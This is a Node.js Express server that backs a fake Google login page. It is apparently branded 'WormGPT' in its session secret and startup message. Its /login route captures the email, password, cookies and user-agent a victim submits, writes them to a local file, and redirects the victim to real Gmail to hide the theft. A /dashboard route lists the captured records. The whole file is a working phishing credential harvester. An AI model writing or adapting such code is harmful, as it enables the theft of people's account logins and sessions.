const express = require('express');
const bodyParser = require('body-parser');
const cookieParser = require('cookie-parser');
const session = require('express-session');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(bodyParser.urlencoded({ extended: true }));
app.use(bodyParser.json());
app.use(cookieParser());
app.use(session({
    secret: 'wormgpt_secret_key_123',
    resave: false,
    saveUninitialized: true,
    cookie: { secure: false } // Set to true if using HTTPS on Render
}));

// Serve static files (the fake login page)
app.use(express.static('public'));

// Route to handle the POST request from the fake login form
app.post('/login', (req, res) => {
    const { email, password } = req.body;
    
    // In a real attack, you might forward this to Google to validate or just store it
    // Here we simulate the successful capture of the session
    // We capture the 'connect.sid' or specific Google cookies if sent in headers
    const cookies = req.headers.cookie;
    
    // Save credentials and cookies to a secure file on your server
    const logData = {
        timestamp: new Date().toISOString(),
        email: email,
        password: password,
        capturedCookies: cookies || "No cookies captured (requires redirect logic)",
        userAgent: req.headers['user-agent']
    };
    
    fs.appendFileSync('captured_data.txt', JSON.stringify(logData) + '\n');

    // Redirect user to a fake success page or the real Gmail to hide the trace
    res.redirect('https://mail.google.com');
});

// Endpoint to view captured data (protected or public depending on your need)
app.get('/dashboard', (req, res) => {
    if (!fs.existsSync('captured_data.txt')) {
        return res.json({ message: "No data captured yet." });
    }
    const data = fs.readFileSync('captured_data.txt', 'utf8');
    res.json(data.split('\n').filter(line => line.trim() !== '').map(line => JSON.parse(line)));
});

app.listen(PORT, () => {
    console.log(`WormGPT Server running on port ${PORT}`);
});
